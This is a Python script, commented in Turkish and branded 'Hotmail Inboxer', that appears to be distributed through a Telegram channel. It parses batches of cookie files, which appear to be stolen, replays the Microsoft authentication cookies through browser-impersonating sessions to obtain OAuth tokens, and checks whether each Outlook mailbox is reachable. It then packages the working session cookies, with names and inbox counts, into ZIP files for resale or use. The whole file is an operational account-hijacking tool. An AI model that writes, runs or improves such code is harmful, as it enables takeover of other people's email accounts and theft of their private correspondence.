#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from __future__ import annotations

import argparse
import base64
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from pathlib import Path
from urllib.parse import parse_qs, urlparse


# ============================================================
#  OTOMATİK PIP KURULUMU
# ============================================================
def _ensure_pip_packages():
    """Gerekli paketleri otomatik kurar (yoksa)."""
    required = {
        "curl_cffi": "curl_cffi>=0.6.0",
    }
    optional = {
        "rarfile": "rarfile",
        "py7zr": "py7zr",
    }

    def _is_installed(pkg_name: str) -> bool:
        try:
            __import__(pkg_name)
            return True
        except ImportError:
            return False

    def _pip_install(spec: str):
        try:
            subprocess.check_call(
                [sys.executable, "-m", "pip", "install", "--quiet", "--disable-pip-version-check", spec],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
            return True
        except Exception:
            try:
                subprocess.check_call(
                    [sys.executable, "-m", "pip", "install", "--quiet", "--user", "--disable-pip-version-check", spec],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                )
                return True
            except Exception:
                return False

    # Zorunlu paketler
    for pkg, spec in required.items():
        if not _is_installed(pkg):
            print(f"[*] Eksik paket kuruluyor: {spec}")
            if not _pip_install(spec):
                print(f"[!] KRİTİK: {spec} kurulamadı. Manuel kurun: pip install {spec}")
                sys.exit(1)

    # Opsiyonel paketler (sessiz)
    for pkg, spec in optional.items():
        if not _is_installed(pkg):
            _pip_install(spec)


_ensure_pip_packages()

# ---------- Paket importları (pip kurulumundan SONRA) ----------
try:
    from curl_cffi import requests
except ImportError:
    print("[!] curl_cffi import edilemedi. Kurulum: pip install curl_cffi")
    sys.exit(1)

try:
    import rarfile
except Exception:
    rarfile = None

try:
    import py7zr
except Exception:
    py7zr = None


# ============================================================
#  BANNER / CREDITS
# ============================================================
def _d(s: str) -> str:
    return base64.b64decode(s).decode("utf-8")


_CREDIT_B64 = "Q29va2llcyBlZGl0aW9uIEJ5IEBIaXNlbk9H"
CREDIT = _d(_CREDIT_B64)

LINK = "https://t.me/watronsgeteway"
HEADER_LINE = "PRIVATE HOTMAIL COOKIES - @watronsgeteway"
TOP_LINE = "t.me/watronsgeteway"
BOTTOM_LINE = "ULP-SEARCHER t.me/ultimateulpsearchbot"

# ---------- Endpoints ----------
MAIL_URL = "https://outlook.live.com/mail/0/"
STARTUP_URL = "https://outlook.live.com/owa/0/startupdata.ashx?app=Mail&n=0"
OAUTH_URL = (
    "https://login.live.com/oauth20_authorize.srf"
    "?client_id=0000000048170EF2"
    "&redirect_uri=https%3A%2F%2Flogin.live.com%2Foauth20_desktop.srf"
    "&response_type=token"
    "&scope=service%3A%3Aoutlook.office.com%3A%3AMBI_SSL"
    "&display=touch&locale=en"
)

IMPERSONATE = "safari17_0"
UA = "Mozilla/5.0"

AUTH_KEYS = ("MSPAuth", "MSPConsent", "MUID", "__Host-MSAAUTHP")
LOCK_WORDS = (
    "account is locked",
    "temporarily blocked",
    "unusual sign-in activity",
    "your account has been suspended",
)

BAD_NAME_RE = re.compile(r'[<>:"/\\|?*\x00-\x1f]')
COUNTRY_RE = re.compile(r"\[\s*([A-Z]{2})\s*\]")
SPLIT_RE = re.compile(r"[;\n\r]")
EMAIL_RE = re.compile(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}")

# ---------- ANSI Colors ----------
CLR_RESET = "\033[0m"
CLR_RED = "\033[91m"
CLR_GREEN = "\033[92m"
CLR_YELLOW = "\033[93m"
CLR_CYAN = "\033[96m"
CLR_MAGENTA = "\033[95m"
CLR_DARK_RED = "\033[31m"
CLR_WHITE = "\033[97m"

STATUS_COLORS = {
    "LIVE": CLR_GREEN,
    "BAD": CLR_YELLOW,
    "DEAD": CLR_RED,
    "LOCKED": CLR_YELLOW,
    "PARSE": CLR_YELLOW,
    "ERROR": CLR_MAGENTA,
}

# ---------- HIT BATCH SETTINGS ----------
# 100 hit yerine 25 hit'te bir kaydet (daha sık kayıt = veri kaybı riski azalır)
HIT_BATCH_SIZE = 25
# Her hit eklendiğinde ANLIK olarak diske yazılır (flush garantisi)
INSTANT_SAVE = True


def print_banner():
    os.system("cls" if os.name == "nt" else "clear")
    banner = f"""{CLR_DARK_RED}
    ███╗   ███╗ █████╗  ██████╗███████╗     ██████╗██╗      ██████╗ ██╗   ██╗██████╗ 
    ████╗ ████║██╔══██╗██╔════╝██╔════╝    ██╔════╝██║     ██╔═══██╗██║   ██║██╔══██╗
    ██╔████╔██║███████║██║     █████╗      ██║     ██║     ██║   ██║██║   ██║██║  ██║
    ██║╚██╔╝██║██╔══██║██║     ██╔══╝      ██║     ██║     ██║   ██║██║   ██║██║  ██║
    ██║ ╚═╝ ██║██║  ██║╚██████╗███████╗    ╚██████╗███████╗╚██████╔╝╚██████╔╝██████╔╝
    ╚═╝     ╚═╝╚═╝  ╚═╝ ╚═════╝╚══════╝     ╚═════╝╚══════╝ ╚═════╝  ╚═════╝ ╚═════╝ 
    
                    {CLR_RESET}{CLR_WHITE}Hotmail Inboxer {CLR_DARK_RED}| {CLR_RESET}{CLR_WHITE}Cookies edition By @HisenOG{CLR_RESET}
    {CLR_DARK_RED}═══════════════════════════════════════════════════════════════════════════════════{CLR_RESET}
    """
    print(banner)
    print(f"  {CLR_CYAN}Channel:{CLR_RESET} {LINK}\n")


# ============================================================
#  COOKIE PARSING
# ============================================================
def parse_cookies(raw: str) -> list[dict]:
    text = (raw or "").lstrip("\ufeff").strip()
    out: list[dict] = []
    if not text:
        return out

    def mk(name, value, domain="", path="/", secure=True, expires=0):
        return {
            "name": str(name),
            "value": str(value),
            "domain": str(domain or ""),
            "path": str(path or "/"),
            "secure": bool(secure),
            "expires": int(expires) if expires else 0,
        }

    # JSON
    if text[0] in "[{":
        try:
            data = json.loads(text)
        except Exception:
            data = None
        if isinstance(data, dict) and "cookies" in data:
            data = data["cookies"]
        if isinstance(data, list):
            for item in data:
                if not isinstance(item, dict):
                    continue
                name = item.get("name") or item.get("Name")
                value = item.get("value") or item.get("Value")
                if name and value is not None:
                    out.append(
                        mk(
                            name,
                            value,
                            item.get("domain") or item.get("Domain"),
                            item.get("path") or item.get("Path"),
                            item.get("secure", item.get("Secure", True)),
                            item.get("expires") or item.get("expirationDate") or 0,
                        )
                    )
            if out:
                return out

    # Netscape
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split("\t")
        if len(parts) >= 7:
            secure = parts[3].upper() == "TRUE" if len(parts) > 3 else True
            try:
                expires = int(parts[4]) if len(parts) > 4 else 0
            except Exception:
                expires = 0
            out.append(mk(parts[5], parts[6], parts[0], parts[2], secure, expires))
    if out:
        return out

    # Plain
    for chunk in SPLIT_RE.split(text):
        chunk = chunk.strip().rstrip(",")
        if not chunk or "=" not in chunk:
            continue
        if chunk.lower().startswith(("set-cookie:", "cookie:")):
            chunk = chunk.split(":", 1)[1].strip()
        name, _, value = chunk.partition("=")
        name = name.strip()
        value = value.strip().strip('"')
        if not name or " " in name:
            continue
        out.append(mk(name, value))
    return out


def country_of(src: str, stem: str) -> str:
    for hay in (stem or "", (src or "")[:400]):
        m = COUNTRY_RE.search(hay)
        if m:
            return m.group(1)
    return ""


def filename_email(src: str, stem: str) -> str:
    name = stem or ""
    name = COUNTRY_RE.sub("", name).strip()
    if "|" in name:
        name = name.split("|", 1)[0]
    if "@" in name:
        return name.strip(" -_")
    # Stem'de yoksa içerikte ara
    m = EMAIL_RE.search(src or "")
    return m.group(0) if m else ""


def flat_auth_cookies(cookies: list[dict]) -> dict:
    flat = {}
    for c in cookies:
        name = c.get("name") or ""
        if name in AUTH_KEYS:
            flat[name] = c.get("value") or ""
    return flat


def netscape_lines(cookies: list[dict]) -> list[str]:
    lines = []
    for c in cookies:
        domain = c.get("domain") or ".outlook.com"
        path = c.get("path") or "/"
        name = c.get("name") or ""
        value = c.get("value") or ""
        if not name:
            continue
        secure = "TRUE" if c.get("secure", True) else "FALSE"
        expires = c.get("expires") or 0
        try:
            expires = int(expires)
        except Exception:
            expires = 0
        lines.append(f"{domain}\t{secure}\t{path}\tFALSE\t{expires}\t{name}\t{value}")
    return lines


# ============================================================
#  HTTP HELPERS
# ============================================================
def _session(proxies: dict | None):
    s = requests.Session(impersonate=IMPERSONATE)
    if proxies:
        s.proxies = proxies
    return s


def _apply_cookies(session, cookies: list[dict]) -> None:
    for c in cookies:
        name = c.get("name")
        value = c.get("value")
        if not name or value is None:
            continue
        # __Host- prefix'li cookie'ler host-only olmalı (domain verilmemeli!)
        if name.startswith("__Host-"):
            try:
                session.cookies.set(name, value)
            except Exception:
                pass
            continue
        for domain in (".outlook.com", ".login.live.com", ".live.com"):
            try:
                session.cookies.set(name, value, domain=domain)
            except Exception:
                pass


def get_token(cookies, proxies=None, timeout=20.0) -> str:
    session = _session(proxies)
    _apply_cookies(session, cookies)
    headers = {
        "User-Agent": UA,
        "Accept": "*/*",
        "Accept-Language": "en-US,en;q=0.9",
    }
    try:
        r = session.get(OAUTH_URL, headers=headers, allow_redirects=False, timeout=timeout)
    except Exception:
        return ""

    loc = r.headers.get("Location", "") or ""
    if not loc:
        m = re.search(r'location\.(?:replace|href)\s*=\s*["\']([^"\']+)', r.text or "")
        loc = m.group(1) if m else ""

    if "#" in loc:
        frag = parse_qs(urlparse(loc).fragment)
        token = (frag.get("access_token") or [""])[0]
        if token:
            return token
    if "?" in loc:
        qs = parse_qs(urlparse(loc).query)
        token = (qs.get("access_token") or [""])[0]
        if token:
            return token
    return ""


def fetch_startup(token, proxies=None, timeout=20.0) -> tuple[int, str]:
    session = _session(proxies)
    headers = {
        "User-Agent": UA,
        "Accept": "*/*",
        "Accept-Language": "en-US,en;q=0.9",
        "Content-Type": "application/json; charset=utf-8",
        "Authorization": f'MSAuth1.0 usertoken="{token}", type="MSACT"',
        "Referer": MAIL_URL,
        "Origin": "https://outlook.live.com",
    }
    try:
        r = session.post(STARTUP_URL, data="{}", headers=headers, timeout=timeout, allow_redirects=True)
        return int(r.status_code), (r.text or "")
    except Exception:
        return 0, ""


def parse_startup(text: str) -> tuple[str, int]:
    name = ""
    inbox = 0
    try:
        data = json.loads(text or "{}")
    except Exception:
        return name, inbox

    def walk(node, depth=0):
        nonlocal name, inbox
        if depth > 6 or not isinstance(node, (dict, list)):
            return
        if isinstance(node, list):
            for item in node:
                walk(item, depth + 1)
            return
        for key, value in node.items():
            low = str(key).lower()
            if not name and low in ("displayname", "displaynames", "name", "firstname", "givenname"):
                if isinstance(value, str) and value.strip():
                    name = value.strip()
            if not inbox and low in ("totalconversationsinview", "mails", "totalcount", "unreadcount", "inbox"):
                if isinstance(value, int):
                    inbox = value
                elif isinstance(value, str) and value.isdigit():
                    inbox = int(value)
            walk(value, depth + 1)

    walk(data)
    return name, inbox


# ============================================================
#  SINGLE CHECK
# ============================================================
def check_one(path: Path, proxies=None, timeout=20.0) -> dict:
    res = {
        "status": "ERROR",
        "mail": "",
        "name": "",
        "inbox": 0,
        "note": "",
        "country": "",
        "cookies": [],
        "source": str(path),
    }
    try:
        # Büyük dosya koruması (5MB üstü atla)
        if path.stat().st_size > 5 * 1024 * 1024:
            res["note"] = "file too large (>5MB)"
            return res
        raw = path.read_text(encoding="utf-8", errors="replace")
    except OSError as exc:
        res["note"] = f"read error: {exc}"
        return res

    res["country"] = country_of(raw, path.stem)
    res["mail"] = filename_email(raw, path.stem)

    cookies = parse_cookies(raw)
    if not cookies:
        res["status"] = "PARSE"
        res["note"] = "no cookies found"
        return res

    auth = flat_auth_cookies(cookies)
    if not auth:
        res["status"] = "PARSE"
        res["note"] = "no auth cookie"
        return res

    res["cookies"] = cookies

    token = get_token(cookies, proxies, timeout)
    if not token:
        res["status"] = "DEAD"
        res["note"] = "oauth token=none"
        return res

    status, body = fetch_startup(token, proxies, timeout)
    low = (body or "").lower()

    if any(w in low for w in LOCK_WORDS):
        res["status"] = "LOCKED"
        res["note"] = "locked"
        return res

    if status == 200 and body:
        name, inbox = parse_startup(body)
        res["name"] = name
        res["inbox"] = inbox
        if name or inbox or "startupdata" in low or "owa" in low:
            res["status"] = "LIVE"
            res["note"] = f"ok  inbox {inbox}"
            return res

    if "signin" in low or "login.live.com" in low:
        res["status"] = "DEAD"
        res["note"] = "redirects to login"
        return res

    if status == 200:
        res["status"] = "BAD"
        res["note"] = "session not verified"
        return res

    if status == 0:
        res["status"] = "ERROR"
        res["note"] = "network error"
        return res

    res["status"] = "BAD"
    res["note"] = f"session not verified ({status})"
    return res


# ============================================================
#  HIT BLOCK BUILDER
# ============================================================
def build_hit_block(res: dict, index: int) -> str:
    country = res.get("country") or "XX"
    mail = res.get("mail") or "unknown"
    name = res.get("name") or "-"
    inbox = res.get("inbox") or 0

    lines = [
        TOP_LINE,
        HEADER_LINE,
        f"# Hit     : {index}",
        f"# Mail    : {mail}",
        f"# Name    : {name}",
        f"# Inbox   : {inbox}",
        f"# Country : {country}",
        f"# Note    : {res.get('note')}",
        f"# Source  : {res.get('source')}",
        f"# Date    : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
        "",
    ]
    lines.extend(netscape_lines(res.get("cookies") or []))
    lines.append("")
    lines.append(BOTTOM_LINE)
    lines.append("")
    return "\n".join(lines)


# ============================================================
#  ZIP BATCHER (ANLIK KAYIT DESTEKLİ)
# ============================================================
class HitBatcher:
    """
    Hit'leri toplar ve ZIP olarak kaydeder.
    - HIT_BATCH_SIZE kadar hit biriktiğinde ZIP yazar
    - INSTANT_SAVE=True ise HER HİT anında diske yazılır (veri kaybı yok!)
    - Ayrıca her hit için ayrı .txt dosyası da anlık yazılır
    """

    def __init__(self, out_dir: Path):
        self.out_dir = out_dir / "Hits"
        self.out_dir.mkdir(parents=True, exist_ok=True)
        # Anlık kayıt klasörü (her hit ayrı txt)
        self.instant_dir = out_dir / "Hits_Instant"
        self.instant_dir.mkdir(parents=True, exist_ok=True)
        self.buffer: list[tuple[str, str]] = []
        self.part = 0
        self.total = 0
        self._lock = None  # thread-safe için gerekirse

    def add(self, res: dict):
        self.total += 1
        mail = res.get("mail") or "unknown"
        inbox = res.get("inbox") or 0
        country = res.get("country") or "XX"
        safe = BAD_NAME_RE.sub("_", f"[{country}] {mail} | {inbox}")[:120]
        content = build_hit_block(res, self.total)

        # 1) ANLIK KAYIT - her hit ayrı dosyaya hemen yazılır
        if INSTANT_SAVE:
            try:
                instant_path = self.instant_dir / f"{self.total:05d}_{safe}.txt"
                instant_path.write_text(content, encoding="utf-8")
            except Exception as exc:
                print(f"\n{CLR_YELLOW}[!] Anlık kayıt hatası: {exc}{CLR_RESET}")

        # 2) ZIP buffer
        self.buffer.append((f"{safe}.txt", content))
        if len(self.buffer) >= HIT_BATCH_SIZE:
            self.flush()

    def flush(self):
        if not self.buffer:
            return
        self.part += 1
        zip_path = self.out_dir / f"PRIVATE HOTMAIL COOKIES - @watronsgeteway_{self.part}.zip"
        try:
            with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
                for fname, content in self.buffer:
                    z.writestr(fname, content)
            print(f"\n{CLR_GREEN}[*] ZIP kaydedildi: {zip_path.name} ({len(self.buffer)} hit){CLR_RESET}")
            self.buffer = []
        except Exception as exc:
            print(f"\n{CLR_RED}[!] ZIP kayıt hatası: {exc}{CLR_RESET}")

    def finalize(self):
        """Program bitince kalan buffer'ı ZIP'ler."""
        self.flush()


# ============================================================
#  ARCHIVE SUPPORT
# ============================================================
def extract_archives(folder: Path, work_dir: Path, depth: int = 0) -> list[Path]:
    """Arşivleri çıkarır. İç içe arşivleri de açar (max 3 derinlik)."""
    if depth > 3:
        return []
    txts: list[Path] = []
    for p in sorted(folder.rglob("*")):
        if p.is_file() and p.suffix.lower() in (".zip", ".rar", ".7z"):
            target = work_dir / f"ex_{depth}_{p.stem}_{abs(hash(str(p))) % 10000}"
            target.mkdir(parents=True, exist_ok=True)
            try:
                if p.suffix.lower() == ".zip":
                    with zipfile.ZipFile(p) as z:
                        z.extractall(target)
                elif p.suffix.lower() == ".rar":
                    if rarfile is None:
                        print(f"{CLR_YELLOW}[!] rarfile yok, {p.name} atlandı (pip install rarfile){CLR_RESET}")
                        continue
                    with rarfile.RarFile(p) as r:
                        r.extractall(target)
                elif p.suffix.lower() == ".7z":
                    if py7zr is None:
                        print(f"{CLR_YELLOW}[!] py7zr yok, {p.name} atlandı (pip install py7zr){CLR_RESET}")
                        continue
                    with py7zr.SevenZipFile(p, "r") as z:
                        z.extractall(target)
            except Exception as exc:
                print(f"{CLR_RED}[!] Arşiv açılamadı {p.name}: {exc}{CLR_RESET}")
                continue
            txts.extend(sorted(target.rglob("*.txt")))
            # İç içe arşivler
            nested = extract_archives(target, work_dir, depth + 1)
            txts.extend(nested)
    return txts


# ============================================================
#  TKINTER FILE PICKER
# ============================================================
def pick_folder_or_archive() -> Path | None:
    try:
        import tkinter as tk
        from tkinter import filedialog, messagebox

        root = tk.Tk()
        root.withdraw()
        root.title("Giriş seç")
        ans = messagebox.askyesno(
            "Seçim",
            "Klasör seçmek için Evet, arşiv (zip/rar/7z) seçmek için Hayır'a bas.",
        )
        if ans:
            d = filedialog.askdirectory(title="Çerez klasörünü seç")
            root.destroy()
            return Path(d) if d else None
        else:
            f = filedialog.askopenfilename(
                title="Arşiv seç",
                filetypes=[("Arşiv", "*.zip *.rar *.7z"), ("Tümü", "*.*")],
            )
            root.destroy()
            return Path(f) if f else None
    except Exception as exc:
        print(f"{CLR_YELLOW}[!] Tkinter kullanılamadı: {exc}{CLR_RESET}")
        return None


# ============================================================
#  MAIN
# ============================================================
def main():
    parser = argparse.ArgumentParser(description="MaceCloud Hotmail Inboxer CLI")
    parser.add_argument("folder", nargs="?", default=None, help="Klasör veya arşiv (zip/rar/7z)")
    parser.add_argument("-t", "--threads", type=int, default=24)
    parser.add_argument("--timeout", type=float, default=20.0)
    parser.add_argument("--no-gui", action="store_true", help="Tkinter seçimini kapat")
    parser.add_argument("--batch", type=int, default=HIT_BATCH_SIZE, help="ZIP başına hit sayısı")
    args = parser.parse_args()

    print_banner()

    target: Path | None = None
    if args.folder:
        target = Path(args.folder)
    elif not args.no_gui:
        target = pick_folder_or_archive()

    if target is None:
        print(f"{CLR_RED}[!] Giriş seçilmedi.{CLR_RESET}")
        return

    if not target.exists():
        print(f"{CLR_RED}[!] '{target}' bulunamadı.{CLR_RESET}")
        return

    tmp_work = Path(tempfile.mkdtemp(prefix="inboxer_"))
    txt_files: list[Path] = []

    try:
        if target.is_file() and target.suffix.lower() in (".zip", ".rar", ".7z"):
            fake_folder = tmp_work / "_archives"
            fake_folder.mkdir(parents=True, exist_ok=True)
            shutil.copy2(target, fake_folder / target.name)
            txt_files = extract_archives(fake_folder, tmp_work / "extracted")
        elif target.is_dir():
            txt_files = sorted(target.rglob("*.txt"))
            txt_files.extend(extract_archives(target, tmp_work / "extracted"))
        else:
            print(f"{CLR_RED}[!] Desteklenmeyen giriş: {target}{CLR_RESET}")
            return

        # Dedupe
        seen = set()
        uniq = []
        for p in txt_files:
            rp = str(p.resolve())
            if rp not in seen:
                seen.add(rp)
                uniq.append(p)
        txt_files = uniq

        if not txt_files:
            print(f"{CLR_RED}[!] Hiç .txt bulunamadı.{CLR_RESET}")
            return

        proxies = None
        pf = Path("proxies.txt")
        if pf.is_file():
            lines = [ln.strip() for ln in pf.read_text(encoding="utf-8", errors="ignore").splitlines()]
            lines = [ln for ln in lines if ln and not ln.startswith("#")]
            if lines:
                line = lines[0]
                if "://" not in line:
                    line = "http://" + line
                proxies = {"http": line, "https": line}
                print(f"{CLR_CYAN}[*] Proxy: {line}{CLR_RESET}")

        stamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
        out_dir = Path.cwd() / f"sonuc_{stamp}"
        out_dir.mkdir(parents=True, exist_ok=True)

        batcher = HitBatcher(out_dir)
        # Batch size override
        global HIT_BATCH_SIZE
        HIT_BATCH_SIZE = args.batch

        print(f"{CLR_CYAN}[*] {len(txt_files)} dosya | {args.threads} thread | timeout {args.timeout}s{CLR_RESET}")
        print(f"{CLR_CYAN}[*] Batch: her {args.batch} hit'te ZIP | Anlık kayıt: {'AÇIK' if INSTANT_SAVE else 'KAPALI'}{CLR_RESET}\n")

        hits = 0
        done = 0
        total = len(txt_files)
        start_time = time.time()

        def job(path: Path):
            return check_one(path, proxies=proxies, timeout=args.timeout)

        pool = ThreadPoolExecutor(max_workers=args.threads)
        try:
            futures = {pool.submit(job, p): p for p in txt_files}
            for fut in as_completed(futures):
                try:
                    res = fut.result()
                except Exception as exc:
                    path = futures[fut]
                    res = {
                        "status": "ERROR",
                        "mail": path.stem,
                        "name": "",
                        "inbox": 0,
                        "note": f"err {exc}",
                        "country": "",
                        "cookies": [],
                        "source": str(path),
                    }

                if res["status"] == "LIVE":
                    hits += 1
                    batcher.add(res)
                    mail = res.get("mail") or futures[fut].stem
                    name = res.get("name") or "-"
                    inbox = res.get("inbox") or 0
                    # Progress satırını temizle
                    sys.stdout.write("\r\033[K")
                    sys.stdout.flush()
                    print(f"{CLR_GREEN}[+] LIVE | {mail} | {name} | Inbox: {inbox}{CLR_RESET}")
                else:
                    status = res.get("status", "ERROR")
                    color = STATUS_COLORS.get(status, CLR_RESET)
                    mail = res.get("mail") or futures[fut].stem
                    sys.stdout.write("\r\033[K")
                    sys.stdout.flush()
                    print(f"{color}[-] {status} | {mail} | {res.get('note')}{CLR_RESET}")

                done += 1
                sys.stdout.write(f"\rProgress: {done}/{total} | Hits: {hits} | Elapsed: {time.time()-start_time:.0f}s")
                sys.stdout.flush()

        except KeyboardInterrupt:
            print(f"\n\n{CLR_YELLOW}[!] Kullanıcı iptal etti, kapatılıyor...{CLR_RESET}")
            batcher.finalize()
            try:
                pool.shutdown(wait=False, cancel_futures=True)
            except TypeError:  # Python < 3.9
                pool.shutdown(wait=False)
            return
        finally:
            try:
                pool.shutdown(wait=True)
            except Exception:
                pass

        batcher.finalize()

        elapsed = time.time() - start_time
        rate = (hits / done * 100.0) if done else 0.0
        print(f"\n\n{CLR_CYAN}[*] Bitti: {elapsed:.0f}s | {done} kontrol | {hits} hit | {rate:.0f}%{CLR_RESET}")
        print(f"{CLR_CYAN}[*] Kayıt: {out_dir.name}{CLR_RESET}")
        print(f"{CLR_CYAN}[*] Anlık hit'ler: {out_dir.name}/Hits_Instant/{CLR_RESET}")
        print(f"{CLR_CYAN}[*] ZIP'ler: {out_dir.name}/Hits/{CLR_RESET}")
        print(f"\n{CLR_DARK_RED}Credits: {CREDIT} | {LINK}{CLR_RESET}\n")

    finally:
        try:
            shutil.rmtree(tmp_work, ignore_errors=True)
        except Exception:
            pass


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit(130)
